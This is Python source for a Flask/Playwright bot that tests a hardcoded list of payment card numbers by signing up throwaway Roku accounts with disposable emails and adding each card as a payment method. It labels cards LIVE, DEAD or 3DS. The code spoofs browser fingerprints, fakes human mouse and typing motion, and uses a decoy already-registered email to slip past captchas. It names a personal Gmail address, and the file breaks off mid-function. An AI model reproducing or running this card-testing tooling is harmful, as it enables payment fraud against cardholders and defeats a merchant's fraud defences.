import os
import re
import time
import base64
import logging
import threading
import random
import math
import requests
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout

# ========== CONFIGURACIÓN ==========
HEADLESS = os.environ.get('HEADLESS', 'false').lower() == 'true'
ROKU_SIGNUP_URL = os.environ.get('ROKU_SIGNUP_URL', 'https://my.roku.com/signup?next=https%3A%2F%2Fwww.roku.com%2F')
ROKU_PAYMENT_URL = 'https://my.roku.com/payment/account'
CAPTCHA_WAIT = int(os.environ.get('CAPTCHA_WAIT', '180'))
MAX_RETRIES_PER_CARD = int(os.environ.get('MAX_RETRIES_PER_CARD', '3'))
MAX_SIGNUP_RETRIES = int(os.environ.get('MAX_SIGNUP_RETRIES', '5'))

# 🔥 TRUCO ANTI-CAPTCHA: email señuelo (ya registrado en Roku)
DECOY_EMAIL = os.environ.get('DECOY_EMAIL', 'federicoperez2826@gmail.com')
DECOY_ERROR_TIMEOUT = int(os.environ.get('DECOY_ERROR_TIMEOUT', '15'))

FIXED_NAME = "aa"
FIXED_LASTNAME = "aa"
FIXED_PASSWORD = "aaaaaaaa"
FIXED_BIRTH_MONTH_VALUE = '1'
FIXED_BIRTH_DAY_VALUE = '15'
FIXED_BIRTH_YEAR_VALUE = '1990'
FIXED_GENDER_VALUES = ['Male', 'M', 'm', 'male', 'Masculino', '1']

BILLING_ADDRESS = "Av. Reforma 123"
BILLING_CITY = "Ciudad de México"
BILLING_REGION = "CDMX"
BILLING_POSTAL = "06000"
BILLING_PHONE = "55" + "".join(random.choices("0123456789", k=8))
FIXED_CVV = "0000"

CARD_INPUTS = [
    "5256784430016294|03|2030|538",
    "5256784430057793|03|2030|712",
    "5256784430073196|03|2030|465",
    "5256784430030097|03|2030|245",
    "5256784430038298|03|2030|445",
    "5256784430072495|03|2030|539",
    "5256784430021690|03|2030|237",
    "5256784430017490|03|2030|678",
    "5256784430038991|03|2030|952",
    "5256784430012590|03|2030|261",
    "5256784430089390|03|2030|425",
    "5256784430096494|03|2030|953",
    "5256784430097591|03|2030|348",
    "5256784430019595|03|2030|237",
    "5256784430003995|03|2030|258"
]

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)
CORS(app)

checking_status = {
    'active': False, 'processed': 0, 'success': 0, 'error': 0,
    'current': '', 'results': [], 'thread': None, 'stop_on_success': False
}


# =====================================================================
# CORREO TEMPORAL
# =====================================================================
class TempEmailGuerrilla:
    BASE = "https://api.guerrillamail.com/ajax.php"

    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0',
            'Accept': 'application/json',
        })
        self.email = None
        self.sid_token = None

    def create(self):
        try:
            r = self.session.get(self.BASE, params={
                "f": "get_email_address", "ip": "127.0.0.1", "agent": "Mozilla/5.0"
            }, timeout=15)
            data = r.json()
            self.email = data.get("email_addr")
            self.sid_token = data.get("sid_token")
            if self.email and self.sid_token:
                logger.info(f"📧 Correo temporal: {self.email}")
                return self.email
        except Exception as e:
            logger.error(f"Error creando correo: {e}")
        return None


# =====================================================================
# CHECKER ROKU — ANTI-DETECCIÓN + TRUCO DECOY
# =====================================================================
class RokuSignupChecker:
    PAUSE = 2.5
    PAYMENT_PAUSE = 3.0
    SELECT_TIMEOUT = 2000

    def __init__(self, headless=False):
        self.headless = headless
        self.url = ROKU_SIGNUP_URL

    # ---------- Stealth JS extendido (sin cambios) ----------
    def _stealth_js(self):
        return """
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'languages', {
                get: () => ['es-MX', 'es', 'en-US', 'en']
            });
            Object.defineProperty(navigator, 'plugins', {
                get: () => [
                    { name: 'PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' },
                    { name: 'Chrome PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' },
                    { name: 'Chromium PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' }
                ]
            });
            if (!window.chrome) {
                window.chrome = {
                    runtime: {},
                    loadTimes: function() {},
                    csi: function() {},
                    app: {}
                };
            }
            if (navigator.permissions && navigator.permissions.query) {
                const originalQuery = navigator.permissions.query.bind(navigator.permissions);
                navigator.permissions.query = (parameters) => (
                    parameters.name === 'notifications' ?
                        Promise.resolve({ state: Notification.permission }) :
                        originalQuery(parameters)
                );
            }
            Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8 });
            Object.defineProperty(navigator, 'deviceMemory', { get: () => 8 });
            Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });

            const getParameter = WebGLRenderingContext.prototype.getParameter;
            WebGLRenderingContext.prototype.getParameter = function(parameter) {
                if (parameter === 37445) return 'Intel Inc.';
                if (parameter === 37446) return 'Intel Iris OpenGL Engine';
                return getParameter.call(this, parameter);
            };

            const originalToDataURL = HTMLCanvasElement.prototype.toDataURL;
            HTMLCanvasElement.prototype.toDataURL = function() {
                const ctx = this.getContext('2d');
                if (ctx) {
                    const imageData = ctx.getImageData(0, 0, this.width, this.height);
                    for (let i = 0; i < imageData.data.length; i += 1000) {
                        imageData.data[i] = imageData.data[i] ^ 1;
                    }
                    ctx.putImageData(imageData, 0, 0);
                }
                return originalToDataURL.apply(this, arguments);
            };

            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Array;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Promise;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Symbol;
        """

    def _random_user_agent(self):
        return random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:123.0) Gecko/20100101 Firefox/123.0",
            "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
        ])

    def _random_viewport(self):
        return random.choice([
            {'width': 1366, 'height': 768},
            {'width': 1920, 'height': 1080},
            {'width': 1536, 'height': 864},
            {'width': 1440, 'height': 900},
            {'width': 1600, 'height': 900},
        ])

    def _cleanup(self, page, context, browser, playwright):
        try:
            if page: page.close()
        except: pass
        try:
            if context: context.close()
        except: pass
        try:
            if browser: browser.close()
        except: pass
        try:
            if playwright: playwright.stop()
        except: pass

    # ---------- Pausa aleatoria humana ----------
    def _human_delay(self, min_s=0.8, max_s=2.5):
        time.sleep(random.uniform(min_s, max_s))

    # ---------- Movimiento de mouse con curva Bezier ----------
    def _bezier_move(self, page, start, end, steps=25):
        try:
            sx, sy = start
            ex, ey = end
            cx = sx + (ex - sx) * 0.5 + random.randint(-100, 100)
            cy = sy + (ey - sy) * 0.5 + random.randint(-100, 100)
            for i in range(1, steps + 1):
                t = i / steps
                x = (1-t)**2 * sx + 2*(1-t)*t * cx + t**2 * ex
                y = (1-t)**2 * sy + 2*(1-t)*t * cy + t**2 * ey
                page.mouse.move(x, y)
                time.sleep(random.uniform(0.005, 0.02))
        except Exception as e:
            logger.debug(f"bezier_move: {e}")

    def _human_move_to(self, page, x, y):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            current = (random.randint(100, vp['width']-100), random.randint(100, vp['height']-100))
            self._bezier_move(page, current, (x, y))
        except:
            try: page.mouse.move(x, y)
            except: pass

    def _warmup(self, page, seconds=8):
        logger.info(f"🔥 Warm-up: simulando actividad humana por {seconds}s...")
        start = time.time()
        vp = page.viewport_size or {'width': 1366, 'height': 768}
        while time.time() - start < seconds:
            try:
                tx = random.randint(150, vp['width'] - 150)
                ty = random.randint(150, vp['height'] - 150)
                self._human_move_to(page, tx, ty)
                self._human_delay(0.4, 1.0)
                if random.random() < 0.4:
                    scroll_amount = random.randint(80, 400)
                    page.mouse.wheel(0, scroll_amount)
                    self._human_delay(0.3, 0.8)
                    if random.random() < 0.6:
                        page.mouse.wheel(0, -random.randint(50, 150))
                    self._human_delay(0.3, 0.8)
                self._human_delay(0.5, 1.5)
            except Exception as e:
                logger.debug(f"warmup: {e}")
                break
        logger.info("🔥 Warm-up completado")

    def _jiggle(self, page):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            tx = random.randint(100, vp['width'] - 100)
            ty = random.randint(100, vp['height'] - 100)
            self._human_move_to(page, tx, ty)
            self._human_delay(0.3, 0.8)
        except: pass

    def _human_type(self, page, locator, value, field_name):
        try:
            locator.scroll_into_view_if_needed(timeout=3000)
            box = locator.bounding_box()
            if box:
                tx = box['x'] + box['width'] * random.uniform(0.4, 0.6)
                ty = box['y'] + box['height'] * random.uniform(0.4, 0.6)
                self._human_move_to(page, tx, ty)
                self._human_delay(0.2, 0.5)
            locator.click()
            self._human_delay(0.3, 0.7)
            locator.fill("")
            self._human_delay(0.2, 0.4)
            for char in value:
                locator.type(char, delay=0)
                if random.random() < 0.15:
                    time.sleep(random.uniform(0.15, 0.4))
                else:
                    time.sleep(random.uniform(0.05, 0.15))
            self._human_delay(0.3, 0.6)
            if locator.input_value() == value:
                logger.info(f"   ✅ {field_name} = '{value}'")
                return True
            return False
        except Exception as e:
            logger.debug(f"human_type {field_name}: {e}")
            return False

    def _try_fill(self, page, candidates, value, field_name):
        for sel in candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0: continue
                if not loc.is_visible() or not loc.is_editable(): continue
                try: loc.evaluate("el => el.style.outline = '3px solid red'")
                except: pass
                if self._human_type(page, loc, value, field_name):
                    return True
            except Exception as e:
                logger.debug(f"   ✗ {field_name} con {sel}: {e}")
        logger.error(f"   ❌ NO se pudo rellenar {field_name}")
        return False

    def _fill_mui_input(self, page, selector_candidates, value, field_name):
        value_digits = re.sub(r'\D', '', value)
        is_numeric = len(value_digits) >= 6
        for sel in selector_candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0: continue
                if not loc.is_visible(): continue
                try: loc.evaluate("el => el.style.outline = '3px solid lime'")
                except: pass
                box = loc.bounding_box()
                if box:
                    tx = box['x'] + box['width'] * random.uniform(0.4, 0.6)
                    ty = box['y'] + box['height'] * random.uniform(0.4, 0.6)
                    self._human_move_to(page, tx, ty)
                    self._human_delay(0.2, 0.5)
                loc.click()
                self._human_delay(0.2, 0.4)
                loc.fill("", timeout=3000)
                self._human_delay(0.1, 0.3)
                for char in value:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.04, 0.12))
                self._human_delay(0.4, 0.8)
                current = loc.input_value()
                current_digits = re.sub(r'\D', '', current)
                match = (current_digits == value_digits) if is_numeric else (current == value)
                if match:
                    logger.info(f"      ✅ {field_name} = '{current}'")
                    return True
            except Exception as e:
                logger.debug(f"      ✗ {field_name}: {e}")
        logger.error(f"      ❌ NO se pudo rellenar {field_name}")
        return False

    def _replace_card_number(self, page, card_number):
        expected_digits = re.sub(r'\D', '', card_number)
        for sel in ['input#roku-pay-card-form-number', 'input[data-cy="roku-pay-card-form-number-input"]', 'input[name="cc_number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible(): continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width']/2, box['y'] + box['height']/2)
                    self._human_delay(0.2, 0.4)
                loc.dblclick()
                self._human_delay(0.3, 0.6)
                page.keyboard.press("Backspace")
                self._human_delay(0.2, 0.4)
                if loc.input_value():
                    loc.fill("")
                    self._human_delay(0.1, 0.3)
                for char in card_number:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.05, 0.15))
                self._human_delay(0.4, 0.8)
                if re.sub(r'\D', '', loc.input_value()) == expected_digits:
                    logger.info(f"      ✅ Número reemplazado = '{loc.input_value()}'")
                    return True
            except: pass
        return False

    def _fill_card_number_smart(self, page, card_number):
        for sel in ['input#roku-pay-card-form-number', 'input[data-cy="roku-pay-card-form-number-input"]', 'input[name="cc_number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible(): continue
                current = loc.input_value() or ""
                if len(re.sub(r'\D', '', current)) >= 13:
                    return self._replace_card_number(page, card_number)
                return self._fill_mui_input(page, [sel], card_number, "Número tarjeta")
            except: continue
        return False

    def _ensure_address_filled(self, page):
        logger.info("   📝 Verificando dirección...")
        fields = [
            (['input#roku-pay-billing-address-line1'], BILLING_ADDRESS, "Dirección"),
            (['input#roku-pay-billing-address-city'], BILLING_CITY, "Ciudad"),
            (['input#roku-pay-billing-address-state'], BILLING_REGION, "Región"),
            (['input#roku-pay-billing-address-postalCode'], BILLING_POSTAL, "Código Postal"),
            (['input#roku-pay-billing-address-phone'], BILLING_PHONE, "Teléfono"),
        ]
        for selectors, value, name in fields:
            filled = False
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible() and loc.input_value().strip():
                        filled = True; break
                except: pass
            if not filled:
                self._fill_mui_input(page, selectors, value, name)
                self._human_delay(0.4, 0.8)

    def _close_modal_x(self, page):
        try:
            btn = page.locator('button:has(svg path[d*="M4.565 4.146"])').first
            if btn.count() > 0 and btn.is_visible():
                self._human_move_to(page, 0, 0)
                btn.click()
                self._human_delay(1.5, 2.5)
                return True
        except: pass
        try:
            page.keyboard.press("Escape")
            self._human_delay(1.0, 2.0)
            return True
        except: pass
        return False

    def _modal_is_open(self, page):
        try: return page.locator('input#roku-pay-card-form-number').first.is_visible()
        except: return False

    def _open_card_panel_normal(self, page):
        try:
            option = page.locator('p:has-text("Tarjeta de crédito o débito")').first
            if option.count() > 0 and option.is_visible():
                box = option.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width']/2, box['y'] + box['height']/2)
                    self._human_delay(0.3, 0.7)
                option.click()
                logger.info("   ✅ Panel abierto")
                self._human_delay(1.5, 2.5)
                return True
        except: pass
        try:
            self._human_delay(0.5, 1.0)
            page.locator('text=Tarjeta de crédito').first.click(timeout=3000)
            logger.info("   ✅ Panel abierto (fallback)")
            self._human_delay(1.5, 2.5)
            return True
        except: pass
        return False

    def _click_replace_payment_method(self, page):
        self._human_delay(1.5, 2.5)
        replace_clicked = False
        try:
            link = page.locator('[data-cy="roku-pay-mop-card-replace-link"]').first
            if link.count() > 0 and link.is_visible():
                box = link.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width']/2, box['y'] + box['height']/2)
                    self._human_delay(0.3, 0.6)
                link.click()
                replace_clicked = True
        except: pass
        if not replace_clicked:
            try:
                link = page.get_by_text('Reemplazar el método de pago').first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    replace_clicked = True
            except: pass
        if not replace_clicked:
            return self._open_card_panel_normal(page)
        self._human_delay(2.0, 3.0)
        return self._open_card_panel_normal(page)

    def _reload_and_reopen_panel(self, page, has_live):
        try: page.goto(ROKU_PAYMENT_URL, wait_until='networkidle', timeout=60000)
        except PlaywrightTimeout: pass
        self._human_delay(self.PAYMENT_PAUSE, self.PAYMENT_PAUSE * 2)
        if self._modal_is_open(page):
            self._close_modal_x(page)
            self._human_delay(1.5, 2.5)
        return self._click_replace_payment_method(page) if has_live else self._open_card_panel_normal(page)

    def _detect_payment_result(self, page, card_last4, timeout=25):
        logger.info(f"   ⏳ Esperando resultado para ****{card_last4}...")
        self._human_delay(2.5, 3.5)
        start = time.time()
        while time.time() - start < timeout:
            try:
                try:
                    if len(page.context.pages) > 1:
                        logger.info(f"   🛡️ Popup → 3DS")
                        return '3DS'
                except: pass
                try:
                    for frame in page.frames:
                        fu = frame.url.lower()
                        if any(k in fu for k in ['challenge', '3dsecure', 'cardinal', 'centinel', 'acs.']):
                            logger.info(f"   🛡️ 3DS (frame)")
                            return '3DS'
                except: pass

                content_lower = page.content().lower()
                content_raw = page.content()

                if any(k in content_lower for k in [
                    '3d secure', 'authentication required', 'verify your identity',
                    'verificación de seguridad', 'challenge required', 'autenticación de tarjeta'
                ]):
                    logger.info(f"   🛡️ 3DS (texto)")
                    return '3DS'

                if 'se produjo un error' in content_lower:
                    logger.warning(f"   ⚠️ 'Se produjo un error' → reintentando")
                    return 'ERROR_TEMP'
                if 'no se puede validar' in content_lower or 'comprueba los datos' in content_lower:
                    logger.info(f"   ❌ DEAD")
                    return 'DEAD'
                if ('se guardó tu método de pago' in content_lower or
                        'se guardo tu metodo de pago' in content_lower):
                    logger.info(f"   ✅ Modal verde → LIVE")
                    self._human_delay(1.0, 2.0)
                    if 'se produjo un error' in page.content().lower(): return 'ERROR_TEMP'
                    if 'no se puede validar' in page.content().lower(): return 'DEAD'
                    return 'LIVE'
                card_pattern = rf'[•●○▪▫◾◽*]{{2,}}\s*{re.escape(card_last4)}\b'
                if re.search(card_pattern, content_raw):
                    logger.info(f"   ✅ Tarjeta ****{card_last4} listada → LIVE")
                    self._human_delay(1.0, 2.0)
                    if 'se produjo un error' in page.content().lower(): return 'ERROR_TEMP'
                    if 'no se puede validar' in page.content().lower(): return 'DEAD'
                    return 'LIVE'
            except Exception as e:
                logger.debug(f"      ✗ detect: {e}")
            time.sleep(1)
        logger.warning(f"   ⚠️ UNKNOWN")
        return 'UNKNOWN'

    def _click_save_button(self, page):
        self._jiggle(page)
        self._human_delay(0.3, 0.8)
        for btn_sel in ['button[data-cy*="submit" i]', 'button[data-cy*="save" i]', 'button[type="submit"]']:
            try:
                btn = page.locator(btn_sel).first
                if btn.count() > 0 and btn.is_visible():
                    box = btn.bounding_box()
                    if box:
                        self._human_move_to(page, box['x'] + box['width']/2, box['y'] + box['height']/2)
                        self._human_delay(0.2, 0.5)
                    btn.click()
                    logger.info(f"      ✅ Clic guardar")
                    return True
            except: continue
        for btn_text in ['Guardar', 'Continuar', 'Save', 'Agregar']:
            try:
                btn = page.get_by_role("button", name=re.compile(btn_text, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    logger.info(f"      ✅ Clic guardar ('{btn_text}')")
                    return True
            except: continue
        return False

    def _select_option_safe(self, select_loc, preferred_values, preferred_labels, field_name):
        if select_loc.count() == 0: return False
        try:
            options = select_loc.evaluate("el => Array.from(el.options).map(o => ({v: o.value, t: o.text}))")
        except: options = []
        for v in preferred_values:
            try:
                select_loc.select_option(value=v, timeout=self.SELECT_TIMEOUT)
                logger.info(f"   ✅ {field_name} = '{v}'")
                self._human_delay(0.2, 0.5)
                return True
            except: pass
        for lbl in preferred_labels:
            try:
                select_loc.select_option(label=lbl, timeout=self.SELECT_TIMEOUT)
                logger.info(f"   ✅ {field_name} = '{lbl}'")
                self._human_delay(0.2, 0.5)
                return True
            except: pass
        for i, opt in enumerate(options):
            v = opt.get('v', '')
            if v and v not in ('', 'default', '-1'):
                try:
                    select_loc.select_option(index=i, timeout=self.SELECT_TIMEOUT)
                    self._human_delay(0.2, 0.5)
                    return True
                except: continue
        return False

    def _detect_captcha_real(self, page):
        captcha_keywords = [
            'verifica que eres humano', 'verificar que eres humano',
            'verify you are human', 'soy humano', "i'm human",
            'i am human', 'no soy un robot', 'presiona y mantén',
            'press and hold', 'completa el captcha', 'complete the captcha',
        ]
        for kw in captcha_keywords:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE))
                count = loc.count()
                for i in range(count):
                    try:
                        if loc.nth(i).is_visible(timeout=300):
                            logger.warning(f"🚨 Captcha: '{kw}'")
                            return True
                    except: continue
            except: pass
        return False

    # ==================================================================
    # 🔥 TRUCO ANTI-CAPTCHA — DETECCIÓN DEL ERROR DE EMAIL EN USO
    # ==================================================================
    def _detect_email_in_use_error(self, page, timeout=DECOY_ERROR_TIMEOUT):
        error_keywords = [
            'ya está en uso', 'ya esta en uso',
            'ya está registrado', 'ya esta registrado',
            'ya está asociado', 'ya esta asociado',
            'ya existe una cuenta', 'ya tiene una cuenta', 'ya tienes una cuenta',
            'correo ya registrado', 'correo ya en uso',
            'correo electrónico ya', 'el correo ya',
            'este correo ya', 'esta dirección de correo ya',
            'no está disponible', 'no esta disponible',
            'already in use', 'already registered', 'already exists',
            'email already', 'email address is already', 'is already associated',
        ]
        start = time.time()
        while time.time() - start < timeout:
            try:
                content = page.content().lower()
                for kw in error_keywords:
                    if kw in content:
                        logger.info(f"   ✅ Error detectado en página: '{kw}'")
                        return True
            except Exception as e:
                logger.debug(f"   ✗ detect_email_error: {e}")
            time.sleep(1)
        return False

    # ==================================================================
    # RELLENO DE FORMULARIO (dividido para reusar con decoy y real)
    # ==================================================================
    def _fill_form_fields(self, page, email, label="EMAIL"):
        """Rellena todos los campos del formulario con el email indicado.
        NO hace warmup, NO hace submit. Retorna True si el email se rellenó."""
        ok_email = self._try_fill(page, ['input[type="email"]', 'input#email'], email, label)
        if not ok_email:
            return False
        self._human_delay(1.0, 2.0)
        self._jiggle(page)

        logger.info("▶️ NOMBRE...")
        self._try_fill(page, ['input#firstname'], FIXED_NAME, "NOMBRE")
        self._human_delay(0.5, 1.2)

        logger.info("▶️ APELLIDO...")
        self._try_fill(page, ['input#lastname'], FIXED_LASTNAME, "APELLIDO")
        self._human_delay(0.5, 1.2)

        logger.info("▶️ PASSWORD...")
        self._try_fill(page, ['input#password'], FIXED_PASSWORD, "PASSWORD")
        self._human_delay(1.0, 2.0)
        self._jiggle(page)

        logger.info("▶️ FECHA...")
        self._select_option_safe(page.locator('select#birthMonth').first,
                                 [FIXED_BIRTH_MONTH_VALUE, '01'], ['Enero'], 'birthMonth')
        self._human_delay(0.4, 0.8)
        self._select_option_safe(page.locator('select#birthDay').first,
                                 [FIXED_BIRTH_DAY_VALUE, '15'], ['15'], 'birthDay')
        self._human_delay(0.4, 0.8)
        self._select_option_safe(page.locator('select#birthYear').first,
                                 [FIXED_BIRTH_YEAR_VALUE, '1990'], ['1990'], 'birthYear')
        self._human_delay(0.8, 1.5)

        logger.info("▶️ SEXO...")
        self._select_option_safe(page.locator('select#gender').first,
                                 FIXED_GENDER_VALUES, ['Masculino', 'Male', 'M'], 'gender')
        self._human_delay(0.8, 1.5)
        self._jiggle(page)

        logger.info("▶️ CHECKBOXES...")
        for cb_id in ['ageAgreement', 'termsAndConditionsAgreement',
                      'latamPrivacyAgreement', 'newsLetterAgreement']:
            loc = page.locator(f'input#{cb_id}').first
            if loc.count() > 0:
                try: loc.check(force=True, timeout=3000)
                except: pass
                self._human_delay(0.4, 0.9)
        self._human_delay(1.5, 2.5)
        return True

    def _fill_registration(self, page, email):
        """Versión legacy con warm-up inicial. Se usa en el fallback."""
        page.wait_for_selector('input', timeout=30000)
        self._human_delay(2.0, 4.0)
        self._warmup(page, seconds=6)
        return self._fill_form_fields(page, email, "EMAIL")

    def _click_continue(self, page, label="Continuar"):
        try:
            btn = page.get_by_role("button", name=re.compile(rf"{label}", re.IGNORECASE))
            if btn.count() == 0:
                logger.warning(f"   ⚠️ No se encontró botón '{label}'")
                return False
            btn.first.scroll_into_view_if_needed(timeout=3000)
            box = btn.first.bounding_box()
            if box:
                self._human_move_to(page, box['x'] + box['width']/2, box['y'] + box['height']/2)
                self._human_delay(0.3, 0.7)
            btn.first.click()
            logger.info(f"   ✅ Clic en '{label}'")
            return True
        except Exception as e:
            logger.error(f"   ❌ No se pudo clicar '{label}': {e}")
            return False

    # ==================================================================
    # 🔥 FLUJO CON EMAIL SEÑUELO (2 FASES) + FALLBACK
    # ==================================================================
    def _register_with_decoy(self, page, real_email):
        """
        Intenta registrar usando el truco del email señuelo.
        1) Rellenar con DECOY_EMAIL → submit → error "ya en uso" (sin captcha)
        2) Cambiar solo el email al real → submit → registro exitoso (sin captcha)
        Si algo falla en el truco, hace fallback al flujo clásico.
        Retorna True si el click de Continuar se ejecutó (con o sin decoy).
        """
        page.wait_for_selector('input', timeout=30000)
        self._human_delay(2.0, 4.0)
        self._warmup(page, seconds=6)

        # ============ FASE 1: DECOY ============
        logger.info("🎭 FASE 1: Submit con email señuelo (calienta sesión, evita captcha)")
        logger.info(f"   📧 Decoy: {DECOY_EMAIL}")

        decoy_ok = self._fill_form_fields(page, DECOY_EMAIL, "EMAIL (decoy)")
        if decoy_ok and self._click_continue(page, "Continuar"):
            logger.info(f"   ⏳ Esperando error 'email en uso' (máx {DECOY_ERROR_TIMEOUT}s)...")
            if self._detect_email_in_use_error(page, timeout=DECOY_ERROR_TIMEOUT):
                logger.info("   ✅ Error 'email en uso' detectado → decoy funcionó")
                self._human_delay(1.5, 2.5)

                # ============ FASE 2: EMAIL REAL ============
                logger.info(f"🎭 FASE 2: Reemplazar con email real: {real_email}")
                try:
                    current_val = page.locator('input[type="email"]').first.input_value()
                    logger.info(f"   📧 Valor actual del field: '{current_val}'")
                except: pass

                if self._try_fill(page, ['input[type="email"]', 'input#email'],
                                  real_email, "EMAIL (real)"):
                    self._human_delay(1.5, 2.5)
                    if self._click_continue(page, "Continuar"):
                        logger.info("   ✅ Segundo submit realizado con email real")
                        return True
                logger.warning("   ⚠️ FASE 2 falló → cayendo a fallback")
            else:
                logger.warning("   ⚠️ No apareció error del decoy → cayendo a fallback")
        else:
            logger.warning("   ⚠️ No se pudo rellenar/enviar el decoy → cayendo a fallback")

        # ============ FALLBACK: flujo clásico ============
        logger.info("🔁 FALLBACK: flujo clásico sin decoy")
        try:
            page.goto(self.url, wait_until='domcontentloaded', timeout=60000)
            self._human_delay(2.0, 4.0)
            if not self._fill_registration(page, real_email):
                logger.error("   ❌ Fallback: no se pudo rellenar")
                return False
            return self._click_continue(page, "Continuar")
        except Exception as e:
            logger.error(f"   ❌ Fallback excepción: {e}")
            return False

    # ==================================================================
    # FLUJO check-card (frontend)
    # ==================================================================
    def check_single_card(self, card_string, amount_str):
        parts = card_string.strip().split('|')
        if len(parts) < 4:
            return {'success': False, 'status': 'ERROR', 'message': 'Formato inválido',
                    'original_status': '⚠️ Error', 'response': {}}

        card_last4 = parts[0][-4:] if len(parts[0]) >= 4 else '????'
        try:
            amount = int(float(amount_str)) if amount_str else 50
        except: amount = 50

        for signup_attempt in range(1, MAX_SIGNUP_RETRIES + 1):
            logger.info(f"═══ [check-card] Intento {signup_attempt}/{MAX_SIGNUP_RETRIES} ****{card_last4} ═══")

            email_client = TempEmailGuerrilla()
            email = email_client.create()
            if not email:
                time.sleep(3); continue

            playwright = browser = context = page = None
            try:
                playwright = sync_playwright().start()
                browser = playwright.firefox.launch(
                    headless=self.headless,
                    firefox_user_prefs={
                        "network.cookie.cookieBehavior": 0,
                        "privacy.trackingprotection.enabled": False,
                        "dom.security.https_only_mode": False,
                        "privacy.resistFingerprinting": False,
                        "webgl.disabled": False,
                        "webgl.force-enabled": True,
                        "media.peerconnection.enabled": False,
                        "beacon.enabled": False,
                        "toolkit.telemetry.enabled": False,
                        "browser.tabs.warnOnOpen": False,
                    }
                )
                context = browser.new_context(
                    user_agent=self._random_user_agent(),
                    viewport=self._random_viewport(),
                    locale='es-MX',
                    timezone_id='America/Mexico_City',
                    permissions=['geolocation'],
                    extra_http_headers={
                        'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
                        'DNT': '1',
                        'Sec-Fetch-Dest': 'document',
                        'Sec-Fetch-Mode': 'navigate',
                        'Sec-Fetch-Site': 'none',
                        'Sec-Fetch-User': '?1',
                        'Upgrade-Insecure-Requests': '1',
                    }
                )
                context.add_init_script(self._stealth_js())
                page = context.new_page()

                logger.info(f"🌐 Navegando a {self.url}")
                page.goto(self.url, wait_until='domcontentloaded', timeout=60000)
                self._human_delay(2.0, 4.0)
                self._warmup(page, seconds=8)

                url_before = page.url

                # 🔥 TRUCO: registrar con decoy→real (o fallback)
                registered = self._register_with_decoy(page, email)
                if not registered:
                    logger.warning(f"[check-card] Intento {signup_attempt}: registro no completado → reintentando")
                    self._cleanup(page, context, browser, playwright)
                    self._human_delay(5, 10)
                    continue

                # Esperar cambio de URL
                url_changed = False
                try:
                    page.wait_for_url(lambda url: url != url_before, timeout=30000, wait_until="domcontentloaded")
                    url_changed = True
                    logger.info(f"📍 URL cambió a: {page.url}")
                except PlaywrightTimeout:
                    logger.warning(f"⚠️ URL sin cambio. Actual: {page.url}")

                if not url_changed or self._detect_captcha_real(page):
                    logger.warning(f"[check-card] Intento {signup_attempt}: captcha o URL sin cambio → reintentando")
                    self._cleanup(page, context, browser, playwright)
                    self._human_delay(5, 10)
                    continue

                self._human_settle(page, seconds=10)

                try:
                    page.goto(ROKU_PAYMENT_URL, wait_until="networkidle", timeout=60000)
                except PlaywrightTimeout: pass
                self._human_settle(page, seconds=5)

                if not self._open_card_panel_normal(page):
                    self._cleanup(page, context, browser, playwright)
                    return {'success': False, 'status': 'ERROR',
                            'original_status': '⚠️ Error', 'message': 'No se pudo abrir panel',
                            'response': {}}

                self._human_delay(self.PAYMENT_PAUSE, self.PAYMENT_PAUSE * 2)

                final_status = 'ERROR'
                for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                    if attempt > 1:
                        logger.info(f"  [check-card] Reintento {attempt}/{MAX_RETRIES_PER_CARD}")
                        self._reload_and_reopen_panel(page, False)
                        self._human_delay(self.PAYMENT_PAUSE, self.PAYMENT_PAUSE * 2)

                    if not self._fill_card_number_smart(page, parts[0]):
                        continue

                    exp_date = f"{parts[1]}/{parts[2]}"
                    self._fill_mui_input(page, ['input#roku-pay-card-form-expiration',
                                                'input[data-cy="roku-pay-card-form-expiration-input"]'],
                                         exp_date, "Fecha exp")
                    self._fill_mui_input(page, ['input#roku-pay-card-form-cvv',
